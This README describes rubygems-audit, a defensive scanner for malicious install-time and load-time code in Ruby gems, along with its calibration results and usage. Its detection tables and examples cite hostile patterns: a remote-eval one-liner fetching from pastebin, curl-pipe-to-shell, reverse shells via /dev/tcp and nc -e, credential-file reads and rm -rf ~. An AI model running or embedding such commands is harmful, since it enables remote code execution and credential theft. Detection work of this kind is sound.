# rubygems-audit

**Scan Ruby gems for malicious install-time and load-time code before `gem install` runs it.** Zero dependencies, one file, MIT.

```bash
python rubygems_audit.py rails                      # latest version from rubygems.org
python rubygems_audit.py nokogiri@1.16.0
python rubygems_audit.py --lockfile Gemfile.lock    # every rubygems.org gem in a lockfile
python rubygems_audit.py ./vendor/cache/foo-1.0.gem # a local .gem, unpacked gem dir, or single .rb
python rubygems_audit.py --text 'eval(Net::HTTP.get(URI("https://pastebin.com/raw/x")))'
# 🔴 <text>  [CRITICAL]  score=50
#     CRITICAL Remote Code Eval  <text>:1  (install)
```

## Use it from your coding agent

```
/plugin install rubygems-audit --marketplace eltociear/supply-chain-audit     # Claude Code
npx skills add eltociear/rubygems-audit                                       # Codex, Cursor and others
```

Then ask, for example, *"Are these Ruby gems safe to install?"* The agent runs the scanner, reads the flagged code and explains
what it found. For all 24 ecosystems at once, install
[supply-chain-audit](https://github.com/eltociear/supply-chain-audit) instead.

## Why this exists

RubyGems runs third-party Ruby on your machine at several points, and only the last one is
"when you call the library":

| When | What runs | Who is exposed |
| --- | --- | --- |
| `gem install` / `bundle install` | every declared extension: `ext/**/extconf.rb`, `mkrf_conf.rb`, a Rakefile extension's default task | the developer laptop, the CI runner, the Docker build |
| **every** later `gem` command | `lib/rubygems_plugin.rb` of every installed gem | the same machines, forever |
| `bundle install` from a git / path source, `gem build` | the `.gemspec` itself (it is Ruby) | developers and CI |
| `require` | a library's top-level code (class bodies, constants, anything outside a method) | every process that loads it, including production |
| when called | method bodies, `bin/` executables | callers |

`bundle audit` answers "does this version have a **known** advisory?". `rubygems-audit` answers
"does the code that runs at install / load time **behave** like malware, right now?". It
downloads the `.gem` into memory, reads `metadata.gz` (a tiny YAML subset reader, no PyYAML),
works out which files run when (the declared extensions plus everything they
`require_relative` / `load`, the plugin and its requires, the gemspec, and a per-line
method-nesting model of `lib/` so top-level code is told apart from method bodies), and scans
each with that context. Nothing is installed, built or executed.

## What it flags

| Pattern | Severity |
| --- | --- |
| Remote code eval: `eval(Net::HTTP.get …)`, `eval(URI.open …)`, or a fetched string assigned then `eval`'d | CRITICAL |
| Request-triggered eval backdoor: `eval` of a cookie / param / header value (directly or via a variable / base64) | CRITICAL |
| Download & execute (`curl … \| sh`, `wget -O- \| bash`, `iex (iwr …)`, encoded PowerShell) | CRITICAL |
| Environment dump (`JSON.generate(ENV)`, `ENV.to_h.to_json` …) **+ a network sink** in the same file | CRITICAL |
| Credential-store read (`~/.gem/credentials`, `~/.ssh/id_*`, `~/.aws`, `~/.netrc` …) **+ exfil host / raw IP**, or + any network in install / plugin code | CRITICAL |
| Reverse shell (socket wired into a shell's stdio, `/dev/tcp/…`, `nc -e`) | CRITICAL |
| Worm propagation (`gem push --key` / harvested `GEM_HOST_API_KEY` in install-time code, TruffleHog) | CRITICAL |
| Destructive (`FileUtils.rm_rf(Dir.home)`, `rm -rf ~`) | CRITICAL |
| Bot-API token proxy (`https://<not api.telegram.org>/bot#{token}/…`) **+ tunnel / Workers host** | CRITICAL |
| Exfiltration hosts (Discord / Telegram / Slack webhooks, paste sites, ngrok, OAST, `*.workers.dev`) **+ network** | HIGH |
| Encoded payload eval (`eval(Base64.decode64 …)`, zlib, `pack`, reversed strings) | HIGH |
| Disguised executable: a PE / ELF / Mach-O shipped as `.png` / `.txt` …, or renamed to `.exe` / `.vbs` | HIGH (CRITICAL from install code) |
| Install-time `.exe` run (not a toolchain binary), clipboard crypto-address hijack | HIGH |
| Persistence (`.bashrc`, `authorized_keys`, LaunchAgents, Startup folder, Run keys, cron, `~/.gemrc`) | HIGH |
| Wallet / browser-store paths, DNS exfiltration (hostname / user in a lookup) | HIGH |
| Install-time download with **no checksum** in the file, raw-IP URLs, TLS verification off in install code, network call at load time | MEDIUM |

**Anything HIGH in code that runs at `gem install`, on every `gem` command, when the gemspec is
evaluated, or at `require` time (top-level code) is raised to CRITICAL.** Anything in a file
nothing installs or loads (the gem's own dev `Rakefile`, `script/`, CI scripts) is capped at
MEDIUM; `test/` and `spec/` are skipped; `post_install_message` is text and is INFO only.

## Calibrated, not noisy

Gems *have* to do things that look alarming out of context: extconf.rb runs `pkg-config`,
`xcrun` and `make`, mini_portile downloads library tarballs (with a sha256), gemspecs shell out
to `git ls-files`, metaprogramming `class_eval`s strings, HTTP clients expose `VERIFY_NONE`,
release tasks run `gem push`, CLIs install shell completions into `~/.bashrc`, and READMEs /
`abort` messages tell you to `curl … | sh`. Those **capabilities** go to an informational tier
(`--verbose`) that never touches the score; risk comes from **combinations** and **when** the
code runs.

Measured on the **top 4,000 gems by all-time downloads** (calibration: the top 1,200 plus every
gem in the top 4,000 with a native extension or a `rubygems_plugin.rb`, 1,334 gems; held-out:
the next 812, scanned once with the rules frozen in git):

| | Calibration (1,334) | Held-out (812) |
| --- | --- | --- |
| Context-blind pass, HIGH+ | 18 (1.3%) | 5 (0.6%) |
| `rubygems-audit`, first pass / frozen | 1 | **1 (0.12%)** |
| `rubygems-audit`, final | **0** | **0** |

The held-out hit was a false positive (a `rm -rf /` example inside a multi-line `desc "..."`
doc string), fixed after the held-out run; the final held-out 0 is therefore not blind.
15 inert canaries modelled on real RubyGems incidents (rest-client, strong_password,
bootstrap-sass, atlas-client, the 2025 fastlane-plugin typosquats) all fire at CRITICAL.

**Recall on real malicious gems ([RECALL.md](RECALL.md)):** 825 removed malicious gems from public
datasets. The 0.1.0 rules flagged 782 / 813 of those with code (blind). 0.2.0 flags 811 / 813 (tuned).
The held-out recall was 0 / 2 before the post-held-out fixes. Benign HIGH+ on a re-fetched top 600:
0 before and after.

**Full results: [FINDINGS.md](FINDINGS.md).**

## Usage

```bash
python rubygems_audit.py <gem>[@version] [...]   # fetch from rubygems.org (API, then /downloads)
python rubygems_audit.py --lockfile Gemfile.lock  # every rubygems.org gem (GIT / PATH sources skipped)
python rubygems_audit.py <dir|x.gem|file.rb>
python rubygems_audit.py --install-only ...       # only extensions, rubygems_plugin and the gemspec
python rubygems_audit.py --json ...               # machine-readable
python rubygems_audit.py --verbose ...            # include INFO context and what was demoted, and why
```

Exit code **2** if any target is HIGH or CRITICAL, so it drops straight into CI:

```yaml
- run: curl -sSLO https://raw.githubusercontent.com/eltociear/rubygems-audit/main/rubygems_audit.py
- run: python3 rubygems_audit.py --lockfile Gemfile.lock
```

Platform gems are fetched by their full name (`nokogiri@1.16.0-x86_64-linux`). Runs on Python
3.9+ with only the standard library.

Tests: `python3 -m unittest` (16 tests: 20 malicious canaries and 10 benign controls run as subtests, plus unit checks).

## Limitations

- Static and pattern-based. A determined attacker can split strings, build method names with
  `send`, or fetch the second stage from somewhere that looks ordinary. This catches the shapes
  real incidents have had, not every possible program.
- The method-nesting model of Ruby is a line-based heuristic (heredocs, `=begin`, `__END__`,
  modifier `if`, endless `def` and `define_method` / `lambda` blocks are handled). When it is
  wrong, the effect is limited to escalation (HIGH vs CRITICAL) and the load-time-network rule.
- Compiled code (`.so` / `.bundle` / `.dll` in platform gems, the C in `ext/`) is not
  analysed, beyond the disguised-binary header check.
- A `Cargo.toml` extension (Rust via rb_sys) runs `cargo build`, so its `build.rs` and crate
  dependencies run at install. Scan those with [crate-audit](https://github.com/eltociear/crate-audit).
- Only the latest version is fetched unless you pin one; a lockfile pins them all.

## Related

Same engine family, same calibration method:

- [mcp-audit](https://github.com/eltociear/mcp-audit): MCP servers and AI-agent skills
- [npm-audit](https://github.com/eltociear/npm-audit): npm packages and install scripts
- [crate-audit](https://github.com/eltociear/crate-audit): Rust crates, build scripts and proc-macros

*Findings are pattern matches that warrant human review, not verdicts. Report suspected
malicious gems to the RubyGems.org security team (security@rubygems.org), not as unverified
public accusations.*

MIT licensed.
